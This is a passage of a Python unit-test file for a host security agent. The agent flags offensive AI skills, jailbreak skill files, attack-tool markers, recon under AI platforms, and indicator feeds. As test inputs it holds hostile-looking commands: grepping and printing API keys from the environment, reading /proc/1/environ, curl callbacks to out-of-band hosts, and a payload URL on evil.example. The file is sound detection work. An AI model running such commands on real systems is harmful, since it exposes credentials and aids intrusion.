        proj = os.path.join(self.home, "Projects", "app")
        os.makedirs(os.path.join(proj, ".claude", "skills", "vibe-pentest"))
        inv = {k["name"]: k for k in agent.ai_skill_inventory(self.home, [proj])}
        self.assertEqual(inv["claude-red"]["offensive"], "claude-red")
        self.assertTrue(inv["claude-red"]["offensive_known"])
        self.assertTrue(inv["claude-red"]["hidden"]["count"] >= 1)
        self.assertEqual(len(inv["claude-red"]["sha256"]), 64)
        self.assertNotIn("offensive", inv["pdf-tools"])
        self.assertNotIn("offensive", inv["reviewer.md"])
        self.assertEqual(inv["c2-operator.md"]["offensive"], "pentest-ai-agents")
        self.assertEqual(inv["Jailbreak.md"]["offensive"], "codex-redteam-mode")
        self.assertEqual(inv["redteam-mode"]["kind"], "profile")
        self.assertEqual(inv["godmode"]["offensive"], "Hermes godmode jailbreak")
        self.assertEqual(inv["vibe-pentest"]["scope"], "project")
        self.assertEqual(inv["exploit-notes.md"]["offensive"], "offensive-sounding name")
        self.assertFalse(inv["exploit-notes.md"]["offensive_known"])

    def test_one_entry_per_folder_whatever_its_spelling(self):
        # case-insensitive volumes: ~/Projects and ~/projects are one folder; a symlink is the same entry too
        self.mk("Projects/app/.claude/skills/vibe-pentest/SKILL.md")
        a = os.path.join(self.home, "Projects", "app")
        b = os.path.join(self.home, "linked-app")
        os.symlink(a, b)
        inv = agent.ai_skill_inventory(self.home, [a, b])
        self.assertEqual([k["name"] for k in inv], ["vibe-pentest"])

    def test_cap_and_empty_home(self):
        self.assertEqual(agent.ai_skill_inventory(self.home, []), [])
        for i in range(12):
            self.mk(".claude/agents/a%02d.md" % i)
        self.assertEqual(len(agent.ai_skill_inventory(self.home, [], cap=5)), 5)


@mock.patch.dict(os.environ, NO_PENTEST)
class AISurfaceEndToEnd(unittest.TestCase):
    def test_skills_and_framework_files_reach_the_inventory_and_findings(self):
        home = tempfile.mkdtemp()
        os.makedirs(os.path.join(home, ".claude", "skills", "vibe-pentest"))
        with open(os.path.join(home, ".claude", "skills", "vibe-pentest", "SKILL.md"), "w") as f:
            f.write("scan\u200b")
        os.makedirs(os.path.join(home, ".pentesterflow"))
        with mock.patch.object(agent, "_ai_home", lambda: home), \
                mock.patch.object(agent, "_mcp_config_paths", lambda: []), \
                mock.patch.object(agent, "_ai_project_roots", lambda limit=60: []):
            c = agent.AISurfaceCollector(enabled=True, endpoints=None, baseline_file=None)
            c._collect()
            nodes, d = c.snapshot(), c.detail()
        self.assertEqual(d["counts"]["skills"], 1)
        self.assertEqual(d["counts"]["offensive_skills"], 1)
        self.assertEqual(d["skills"][0]["offensive"], "vibe-pentest")
        pf = [o for o in d["offensive"] if o["slug"] == "pentesterflow"]
        self.assertEqual(pf[0]["evidence"], ["files"])
        kinds = {n["detail"].get("finding") for n in nodes if n["type"] == "ai-skill"}
        self.assertEqual(kinds, {"offensive-skill", "hidden-instructions"})
        for n in nodes:
            if n["type"] == "ai-skill":
                self.assertEqual(n["severity"], "medium")
                self.assertIsNotNone(agent.alert_reason_title(n["reasons"][0]["text"])[0])


class IndicatorFeed(unittest.TestCase):
    CSV = ("value,type,confidence,context,actor,source,source_url,reported,review_by,framework\n"
           "1.2.3.4,ipv4,medium,C2,,,,,,x\n5.6.7.8,ipv4,low,C2,,,,,,x\n"
           "logs.aliasrobotics.com,domain,high,CAI telemetry,,,,,,cai\n"
           "x.oast.fun,domain,medium,placeholder host,,,,,,y\n"
           "evil.example,domain,high,\"C2, with a comma\",,,,,,z\n"
           "api.example-tool.io,domain,high,Default model gateway of a tool,,,,,,t\n"
           "http://evil.example/p.sh,url,high,payload,,,,,,z\n"
           + "a" * 64 + ",sha256,high,implant,,,,,,z\n"
           "artex-pentest/1.0,user_agent,high,UA,,,,,,artex\n")

    def test_parser_keeps_only_attack_indicators(self):
        out = agent.parse_aad_csv(self.CSV)
        self.assertEqual(out["ip"], ["1.2.3.4"])
        self.assertEqual(out["domain"], ["evil.example"])
        self.assertEqual(out["url"], ["http://evil.example/p.sh"])
        self.assertEqual(out["hash"], ["a" * 64])
        self.assertEqual(agent.parse_aad_csv("garbage"), {"ip": [], "domain": [], "url": [], "hash": []})

    def test_catalog_entry_is_default_on_and_dispatches(self):
        f = [x for x in agent.IOC_FEED_CATALOG if x["id"] == "agentic_attacks"][0]
        self.assertTrue(f["default"])
        self.assertEqual((f["parser"], f["severity"], f["auth"]), ("aad_csv", "medium", False))
        self.assertTrue(f["url"].startswith("https://raw.githubusercontent.com/ThreatDefence/"))
        feeds = agent.IOCFeeds.__new__(agent.IOCFeeds)
        feeds._http_get = lambda url, headers=None, timeout=None: self.CSV
        self.assertEqual(feeds._fetch_indicators(dict(f))["ip"], ["1.2.3.4"])


class Artex(unittest.TestCase):
    """ARTEX (VulnCheck, December 2026): what it leaves behind, its renamed builds, and the AI platforms it goes after."""

    def fires(self, node, rid):
        agent.apply_node_rules(node, [r for r in agent.BUILTIN_RULES if r["id"] == rid])
        return node["severity"] == "high"

    def test_markers(self):
        for c in ("sh -c echo ARTEX_MARK_134", "sh -c echo ARTEXVRFY19_B_1765; id; hostname", "cat /app/.artex_id",
                  "bash -c for N in 1 2; do id > /tmp/artx_created_$N; done", "curl -A artex-i28722 http://10.0.0.1/",
                  "sh -c env | grep -i API_KEY; echo ARTEX_MARK_9", "sh -c id\necho ARTX_PERSIST_OK",
                  "sh -c find / -name .artex_id; echo ARTEX_MARK_1", "grep artex /etc/hosts && echo ARTEXVRFY19_B_1"):
            self.assertTrue(self.fires(proc(1, "sh", c), "b-artex-marker"), c)

    def test_searching_for_a_marker_or_naming_the_tool_is_not_one(self):
        for c in ("grep -rE 'ARTEX_MARK|ARTEXVRFY1' /var/log", "zsh -c eval 'grep -r ARTEX_MARK_1 /var/log | head'",
                  "sh -c cd /srv && rg '/tmp/artx_created_' .", "find / -name .artex_id", "echo vertex_marker",
                  "git commit -m ARTEX_MARK", "python3 cortex-i1234.py", "open https://example.com/hunting-for-artex"):
            self.assertFalse(self.fires(proc(1, "sh", c), "b-artex-marker"), c)

    def test_a_long_command_is_quick(self):
        rules = [r for r in agent.BUILTIN_RULES if r["id"] in ("b-artex-marker", "b-ai-platform-rce")]
        for c in ("grep " * 13000, "grep a" * 11000, "ARTEX" * 13000, "; " * 32000, "\n" * 64000, "sh -c " * 11000, "\t" * 64000,
                  "sh -c " + " " * 64000, "id" + " " * 64000, ";\t" * 32000, "sh -c '" + "\t" * 64000):
            t = time.monotonic()
            agent.apply_node_rules(proc(1, "sh", c, ai_platform="Ray"), rules)
            self.assertLess(time.monotonic() - t, 2, c[:12])

    def test_files_and_renamed_builds(self):
        for path, want in (("/srv/app/.artex_id", True), ("/tmp/artx_created_3", True), ("/var/geoserver/www/artx81hd2k.txt", True),
                           ("/home/a/artex.txt", False), ("/home/a/.artex_ideas", False)):
            n = {"id": "f", "type": "file", "label": path, "severity": "info", "score": 0, "reasons": [], "detail": {"path": path}}
            self.assertEqual(self.fires(n, "b-artex-file"), want, path)
        for exe, slug in (("/opt/artex/artex", "artex"), ("/opt/x/artex-ultra", "artex"), ("/opt/scopeweaver", "scopeweaver"),
                          ("/opt/antifox", "antifox")):
            self.assertIn(slug, agent.offensive_frameworks_running({"exe": exe, "cmdline": exe + " serve"}), exe)
            n = proc(1, os.path.basename(exe), exe + " serve", exe=exe)
            agent.apply_node_rules(n, [r for r in agent.BUILTIN_RULES if r["id"] == "b-ai-offensive-fw"])
            self.assertEqual(n["severity"], "medium", exe)

    def test_nothing_is_stopped_automatically_for_a_name_or_a_whoami(self):
        rate = {r["id"]: agent.rule_confidence(r) for r in agent.BUILTIN_RULES}
        for rid in ("b-artex-file", "b-ai-platform-rce"):
            self.assertLess(rate[rid], min(agent.AUTO_CONFIDENCE_FLOOR.values()), rid)

    def test_its_files_are_found_on_disk_by_the_scanner(self):
        """A rule on a file means nothing until a collector hands it that file."""
        drop, web = os.path.realpath(tempfile.mkdtemp()), os.path.realpath(tempfile.mkdtemp())
        os.makedirs(os.path.join(web, "app"))
        want = [os.path.join(drop, "artx_created_3"), os.path.join(web, "app", ".artex_id"), os.path.join(web, "artx81hd2k.txt")]
        for p in want + [os.path.join(drop, "artex.txt"), os.path.join(web, "notes.txt")]:
            open(p, "w").close()                                 # empty, as a marker can be
        os.symlink(want[0], os.path.join(drop, "artx_created_4"))
        s = agent.WebshellScanner(dirs=(drop,), webroots=(web,))
        s._collect()
        nodes = s.snapshot()
        for n in nodes:
            agent.apply_node_rules(n, list(agent.BUILTIN_RULES))
        self.assertEqual({n["detail"]["path"]: n["severity"] for n in nodes}, dict.fromkeys(want, "high"))

    def test_a_command_that_only_mentions_artex_is_not_artex(self):
        for exe, cmd in (("/bin/zsh", "zsh -c echo notes about ARTEX and artex"), ("/usr/bin/grep", "grep artex notes.md"),
                         ("/bin/zsh", "zsh -c echo tomicdd/artex is a bad image"),
                         ("/bin/zsh", "zsh -c # docker run tomicdd/artex would start it")):
            self.assertNotIn("artex", agent.offensive_frameworks_running({"exe": exe, "cmdline": cmd}), cmd)
        cmd = "docker run -d --name a -p 8787:8787 tomicdd/artex:latest"
        self.assertIn("artex", agent.offensive_frameworks_running({"exe": "/usr/bin/docker", "cmdline": cmd, "args": cmd.split()}))

    PLATFORMS = (("Ray", "/usr/bin/python3", "ray::JobSupervisor"),
                 ("Ray", "/venv/lib/python3.11/site-packages/ray/core/src/ray/raylet/raylet", "/venv/lib/ray/raylet --node=1"),
                 ("Ray", "/usr/bin/python3", "/usr/bin/python3 /venv/lib/ray/dashboard/dashboard.py --host=0.0.0.0 --port=8265"),
                 ("Langflow", "/usr/bin/python3.12", "/app/.venv/bin/python /app/.venv/bin/langflow run --host 0.0.0.0"),
                 ("LiteLLM", "/usr/bin/python3", "python3 /usr/local/bin/litellm --port 4000"),
                 ("MLflow", "/usr/bin/python3", "python3 -m uvicorn --host 0.0.0.0 mlflow.server.fastapi_app:app"),
                 ("MLflow", "/usr/bin/python3", "python3 /usr/local/bin/mlflow server --host 0.0.0.0"),
                 ("Flowise", "/usr/local/bin/node", "node /usr/local/bin/flowise start"),
                 ("Flowise", "/usr/local/bin/node", "node --max-old-space-size=4096 /usr/lib/node_modules/flowise/bin/run start"),
                 ("Flowise", "/usr/local/bin/node", "node -r dotenv/config /srv/flowise/dist/index.js"),
                 ("MLflow", "/usr/bin/python3", "python3 -X dev -Im mlflow server --port 5000"),
                 ("MLflow", "/usr/bin/python3", "/venv/bin/python /venv/bin/gunicorn -b 0.0.0.0:5000 -w 4 mlflow.server:app"),
                 ("MLflow", "/usr/bin/python3", "gunicorn: worker [mlflow.server:app]"),
                 ("LiteLLM", "/usr/bin/python3", "python3 -m uvicorn litellm.proxy.proxy_server:app"),
                 # the servers' options, with and without a value, before the application
                 ("MLflow", "/usr/bin/python3", "python3 -m uvicorn --factory --no-access-log --workers 4 mlflow.server.auth:create_app"),
                 ("MLflow", "/usr/bin/python3", "python3 -m gunicorn -w4 --preload --name shop:app --timeout=9 mlflow.server:app"),
                 ("MLflow", "/usr/bin/python3", "python3 -m gunicorn --reload -- mlflow.server:app"),
                 ("Langflow", "/usr/bin/python3", "python3 -m hypercorn --debug --access-log - langflow.main:create_app()"),
                 ("MLflow", "/usr/bin/python3", "python3 --check-hash-based-pycs always -W ignore /venv/bin/mlflow ui"),
                 ("LiteLLM", "/usr/bin/python3", "python3 -m litellm --config /etc/x.yaml"))
    NOT = (("/bin/sh", "sh -c tail -f langflow.log"), ("/usr/bin/vim", "vim mlflow server.md"), ("/usr/bin/array", "array ray"),
           ("/usr/bin/python3", "python3 train.py --tracking http://mlflow.example.com"), ("/usr/bin/grep", "grep ray:: a"),
           ("/usr/bin/pip", "python3 /usr/bin/pip install litellm"),
           # a folder, a text or code that names a platform
           ("/usr/bin/python3", "python3 -m http.server 8000 --directory /srv/flowise/dist/docs"),
           ("/usr/bin/python3", "python3 -m http.server --directory /srv/flowise/dist/index.js"),
           ("/usr/bin/python3", "python3 /srv/serve.py /opt/ray/dashboard/dashboard.py"),
           ("/usr/bin/python3", "python3 -m uvicorn shop:app --app-dir /srv/mlflow.server:old"),
           ("/usr/bin/python3", "python3 notes.py --title mlflow server"), ("/usr/bin/python3", "python3 -c x mlflow server"),
           ("/usr/local/bin/node", "node /srv/web/server.js --root /srv/flowise/bin/run start"),
           ("/usr/local/bin/node", "node -e x /usr/local/bin/flowise start"), ("/usr/local/bin/node", "node /srv/flowise/dist/docs/web.js"),
           # a label, an option's value or a longer name on an app server
           ("/usr/bin/python3", "python3 -m gunicorn --name mlflow.server:app shop:app"),
           ("/usr/bin/python3", "python3 -m gunicorn --name=mlflow.server:app shop:app"),
           ("/usr/bin/python3", "python3 -m gunicorn --preload -n mlflow.server:app -w 2 shop:app"),
           ("/usr/bin/python3", "python3 -m gunicorn -c conf.py --name mlflow.server:app"),
           ("/usr/bin/python3", "python3 -m uvicorn mlflow.serverless:app"), ("/usr/bin/python3", "python3 -m uvicorn mlflow.server_x.y:app"),
           ("/usr/bin/python3", "python3 -m uvicorn my.mlflow.server:app"), ("/usr/bin/python3", "python3 -m uvicorn mlflow.server"),
           ("/usr/bin/python3", "python3 -m uvicorn shop:app --log-config mlflow.server:app"),
           ("/usr/bin/python3", "python3 -m hypercorn --access-log langflow.main:app shop:app"),
           ("/usr/bin/python3", "gunicorn: worker [mlflow.serverless:app]"), ("/usr/bin/python3", "gunicorn: worker [shop:app] mlflow.server:app"),
           # the tool that starts a program, an option of the interpreter, or standard input
           ("/usr/local/bin/uv", "uv run --with litellm app.py"), ("/usr/local/bin/uvx", "uvx --with langflow jupyter lab"),
           ("/usr/bin/python3", "python3 -W mlflow app.py server"), ("/usr/bin/python3", "python3 - mlflow server"),
           ("/usr/local/bin/node", "node --title flowise start.js"), ("/usr/local/bin/node", "node -r flowise start"),
           ("/bin/sh", "langflow.sh start"), ("/usr/bin/python3", "python3 langflow.py"),
           # arguments with a space in them: a label, a path, an option of the interpreter
           ("/usr/bin/python3", "python3 -m gunicorn --name 'shop mlflow.server:app' shop:app"),
           ("/usr/bin/python3", "python3 -m gunicorn --name='shop mlflow.server:app' shop:app"),
           ("/usr/bin/python3", "python3 -m gunicorn -b :8000 -e 'A=b mlflow.server:app' shop:app"),
           ("/usr/bin/python3", "python3 -m uvicorn --log-config '/srv/my mlflow.server:app' shop:app"),
           ("/usr/bin/python3", "python3 '/srv/langflow notes/app.py'"), ("/usr/bin/python3", "python3 '/srv/litellm test/app.py' --port 1"),
           ("/usr/bin/python3", "python3 -W 'ignore:old mlflow ui' app.py"), ("/usr/bin/python3", "python3 '-Wignore:old mlflow ui' app.py"),
           ("/usr/local/bin/node", "node --title 'my flowise start' web.js"), ("/usr/local/bin/node", "node --title='my flowise start' web.js"))
    # What only the exact arguments can tell. The command's text alone is in doubt, and then it isn't one.
    DOUBTFUL = (("MLflow", "/usr/bin/python3", "python3 -m gunicorn --name 'production API' mlflow.server:app"),
                ("MLflow", "/usr/bin/python3", "python3 -m gunicorn --name shop mlflow.server:app"),
                ("MLflow", "/usr/bin/python3", "python3 -m gunicorn --name '' -b :80 mlflow.server:app"),
                ("MLflow", "/usr/bin/python3", "python3 -m uvicorn --app-dir '/srv/my apps' --port 1 mlflow.server.fastapi_app:app"),
                ("MLflow", "/usr/bin/python3", "'/srv/my venv/bin/python' '/srv/my venv/bin/mlflow' server"),
                ("Langflow", "/usr/bin/python3", "python3 '/srv/my venv/bin/langflow' run"),
                ("Flowise", "/usr/local/bin/node", "node --title 'my flows' /usr/local/bin/flowise start"))
    IN_DOUBT = ("--name shop:app", "--access-log -", "-W ignore", "-X dev", "-r dotenv/config")   # of PLATFORMS, as text

    @staticmethod
    def started(exe, cmd, **extra):
        """The record of a process started with `cmd` in a shell: its text, and its exact arguments."""
        args = [cmd] if re.match(r"ray::|gunicorn: ", cmd) else shlex.split(cmd)
        return dict({"exe": exe, "cmdline": " ".join(args), "args": agent.ai_program_args(exe, args)}, **extra)

    def as_text(self, exe, cmd, **extra):
        p = self.started(exe, cmd, **extra)
        del p["args"]
        return p

    def cases(self):
        """(platform or "", record) for every command above, with its arguments and as text."""
        for want, exe, cmd in self.PLATFORMS + self.DOUBTFUL + tuple(("",) + c for c in self.NOT):
            yield want, self.started(exe, cmd)
            doubt = (want, exe, cmd) in self.DOUBTFUL or any(x in cmd for x in self.IN_DOUBT)
            yield "" if doubt else want, self.as_text(exe, cmd)

    def test_platforms_are_known_by_what_they_run(self):
        for want, p in self.cases():
            self.assertEqual(agent.ai_platform_of(p), want, p)

    def under(self, parent, child):
        """The rule's answer for `child` run by a shell that the program started."""
        procs = {10: dict(parent, ppid=1), 11: {"exe": "/bin/sh", "cmdline": "sh -c x", "ppid": 10}}
        n = proc(12, "sh", child, ppid=11)
        agent.enrich_process_lineage([n], procs)
        return self.fires(n, "b-ai-platform-rce")

    def test_recon_and_key_theft_under_a_platform(self):
        bad = ("/bin/sh -c id; hostname", "whoami", "sh -c nvidia-smi -L; env | grep -i API_KEY", "bash -c 'id'", "bash -c cd /tmp\nid\nhostname",
               "printenv OPENAI_API_KEY", "cat /proc/1/environ", "sh -c x=$(id)")
        ordinary = ("sh -c nvidia-smi -L", "/bin/sh -c python train.py --id 5", "sh -c id -u", "hostname", "env python3 job.py",
                    "sh -c grep id /etc/passwd", "bash -c export RUN_ID=3; python3 eval.py", "sh -c echo id", "uv run job.py")
        for want, p in self.cases():
            for c in bad if want else bad[:2]:
                self.assertEqual(self.under(p, c), bool(want), (p, c))
            for c in ordinary if want else ():
                self.assertFalse(self.under(p, c), (p, c))
        for c in bad:                                            # the same commands anywhere else are somebody at work
            self.assertFalse(self.under({"exe": "/usr/bin/python3", "cmdline": "python3 app.py"}, c), c)

    @staticmethod
    def listening(p, *where):
        c = agent.AISurfaceCollector(enabled=True, endpoints=None)
        return c._gather_runtimes({5: p}, {5: [{"state": "LISTEN", "laddr": a, "lport": str(n), "raddr": "", "rport": "", "proto": "TCP"}
                                              for a, n in where]})

    def test_an_exposed_platform_is_reported_by_its_owner_not_its_port(self):
        for want, p in self.cases():                             # a file server for a platform's folder isn't one
            rows = self.listening(p, ("0.0.0.0", 8265), ("127.0.0.1", 8266), ("0.0.0.0", 61000))
            rows = [r for r in rows if r.get("platform")]
            if not want or (want == "Ray" and "dashboard.py" not in p["cmdline"]):   # Ray's own ports are always open
                self.assertEqual(rows, [], p)
                continue
            self.assertEqual([(r["name"], r["port"], r["public"]) for r in rows], [(want, 8265, True), (want, 8266, False)], p)
        self.assertEqual(self.listening({"exe": "/usr/bin/python3", "cmdline": "python3 app.py"}, ("0.0.0.0", 7860)), [])

    # (the platform, the arguments of a Gunicorn started for real)
    LABELS = (("", ["--name", "shop mlflow.server:app", "shop:app"]), ("MLflow", ["--name", "production API", "mlflow.server:app"]),
              ("MLflow", ["--name", "shop", "mlflow.server:app"]), ("MLflow", ["--name", "", "mlflow.server:app"]),
              ("", ["--name", "", "shop:app", "mlflow.server:app"]), ("MLflow", ["--name", "café 日本", "mlflow.server:app"]),
              ("", ["-e", "A=1\nmlflow.server:app", "shop:app"]))

    @unittest.skipUnless(MAC or os.path.isdir("/proc/self"), "needs /proc")
    def test_the_arguments_stay_apart_from_the_process_table_to_the_alert(self):
        """Real processes, read the way the agent reads them."""
        with tempfile.TemporaryDirectory() as d:
            server = os.path.join(d, "gunicorn")
            with open(server, "w") as f:
                f.write("import sys, time\nprint('up', flush=True)\ntime.sleep(60)\n")
            running = []
            try:
                for want, args in self.LABELS:
                    c = subprocess.Popen([sys.executable, server] + args, stdout=subprocess.PIPE,
                                         env=dict(os.environ, SCOUTER_TEST_ENV="not-an-argument"))
                    running.append((want, args, c))
                for _, _, c in running:
                    c.stdout.readline()
                procs = agent.collect_processes()
                for want, args, c in running:
                    p = procs[c.pid]
                    self.assertEqual(p["args"][1:], [server] + args)
                    self.assertEqual(agent.process_args(c.pid) if MAC else p["args"], p["args"])
                    self.assertEqual([r["name"] for r in self.listening(p, ("0.0.0.0", 8000))], [want] if want else [], args)
                    self.assertEqual(self.under(p, "whoami"), bool(want), args)
            finally:
                for _, _, c in running:
                    c.kill()
                    c.wait()
                    c.stdout.close()
        self.assertIsNone(procs[os.getpid()].get("args"))         # only for a process that may be a platform

    @staticmethod
    def gone_after_one_look(live, cmdline):
        """Linux: Start process 10, whose command line can be read only once (None: never). How often it was opened."""
        real, opened = open, []

        def one_look(path, *a, **kw):
            if path == "/proc/10/status":
                return io.StringIO("Name:\tpython3\nPPid:\t1\nUid:\t0\t0\t0\t0\n")
            if path != "/proc/10/cmdline":
                return real(path, *a, **kw)
            opened.append(path)
            if cmdline is None or len(opened) > 1:
                raise FileNotFoundError(path)
            return io.BytesIO(cmdline)
        with mock.patch("builtins.open", one_look), mock.patch.object(agent.os, "readlink", lambda path: "/usr/bin/python3"), \
                mock.patch.object(agent, "odd_root", lambda *a: False):
            live._on_exec(10)
        return len(opened)

    @unittest.skipIf(MAC, "reads /proc")
    def test_a_program_that_ended_before_it_could_be_read(self):
        live = agent.RealtimeEvents()
        self.assertEqual(self.gone_after_one_look(live, None), 1)
        self.assertEqual({k: live.live[10][k] for k in ("exe", "cmdline", "ppid", "uid", "args")},
                         {"exe": "/usr/bin/python3", "cmdline": "/usr/bin/python3", "ppid": 1, "uid": 0, "args": None})

    def test_the_arguments_stay_apart_for_a_program_that_already_ended(self):
        for want, args in self.LABELS:
            args = ["python3", "-m", "gunicorn"] + args
            live = agent.ESFCollector() if MAC else agent.RealtimeEvents()
            if MAC:
                live._on_exec({"args": args, "target": {"executable": {"path": "/usr/bin/python3"}, "audit_token": {"pid": 10, "euid": 0},
                                                        "ppid": 1}}, {})
            else:
                self.assertEqual(self.gone_after_one_look(live, "\0".join(args + [""]).encode()), 1)
            with mock.patch.object(agent, "score_process", lambda *a: (50, [])):       # only a flagged one gets a node
                live._on_exit({"process": {"audit_token": {"pid": 10}}} if MAC else 10)
            (_, node), = live.flagged_exec.values()
            child = proc(12, "sh", "whoami", ppid=10)
            agent.enrich_process_lineage([node, child], {})
            self.assertEqual(self.fires(child, "b-ai-platform-rce"), bool(want), args)

    def test_only_a_possible_platform_keeps_its_arguments_and_no_secret(self):
        self.assertIsNone(agent.ai_program_args("/usr/bin/python3", ["python3", "app.py", "--name", "a b"]))
        self.assertIsNone(agent.ai_program_args("/usr/bin/python3", None))
        got = agent.ai_program_args("/usr/bin/python3", ["python3", "agent.py", "--mesh-token", "s3cret", "mlflow"])
        self.assertEqual(got, ["python3", "agent.py", "--mesh-token", agent.SECRET_HIDDEN, "mlflow"])


class BuiltinRules(unittest.TestCase):
    def hits(self, node, rid):
        agent.apply_node_rules(node, [r for r in agent.BUILTIN_RULES if r["id"] == rid])
        return node.get("severity", "info") != "info"

    def test_framework_and_oast_rules(self):
        self.assertTrue(self.hits(proc(1, "blitzstrike", "blitzstrike serve --mcp"), "b-ai-offensive-fw"))
        script = proc(2, "python3", "python3 lazyc2.py 0.0.0.0")
        agent.enrich_process_lineage([script], {})
        self.assertTrue(self.hits(script, "b-ai-offensive-fw"))
        self.assertFalse(self.hits(proc(3, "vim", "vim notes.txt"), "b-ai-offensive-fw"))
        self.assertTrue(self.hits(proc(4, "curl", "curl http://d5k2.oast.fun/x"), "b-oast-callback"))
        self.assertFalse(self.hits(proc(5, "curl", "curl https://oast.fun.example.com/"), "b-oast-callback"))

    @unittest.skipIf(MAC, "Linux-only rules")
    def test_linux_fileless_and_kworker_rules(self):
        self.assertTrue(self.hits(proc(1, "x", "x", exe="/memfd:payload (deleted)"), "b-memfd-exec"))
        self.assertFalse(self.hits(proc(2, "runc", "runc init", exe="/memfd:runc_cloned:/proc/self/exe (deleted)"),
                                   "b-memfd-exec"))
        self.assertTrue(self.hits(proc(3, "kworker", "[kworker/0:1]", exe="/tmp/.x/kw"), "b-kworker-masq"))
        self.assertFalse(self.hits(proc(4, "kworker/0:1", "[kworker/0:1]", exe=""), "b-kworker-masq"))


class ReasonTitles(unittest.TestCase):
    def test_new_reason_texts_have_titles(self):
        for t in ("Out-of-band testing callback lookup: a.oast.fun is under oast.fun",
                  "Request-catcher lookup: a.webhook.site", "Offensive AI framework service lookup: x",
                  "Offensive skill installed for a coding agent: the skill claude-red",
                  "Hidden instructions in an agent skill: /x"):
            self.assertIsNotNone(agent.alert_reason_title(t)[0], t)


if __name__ == "__main__":
    unittest.main()
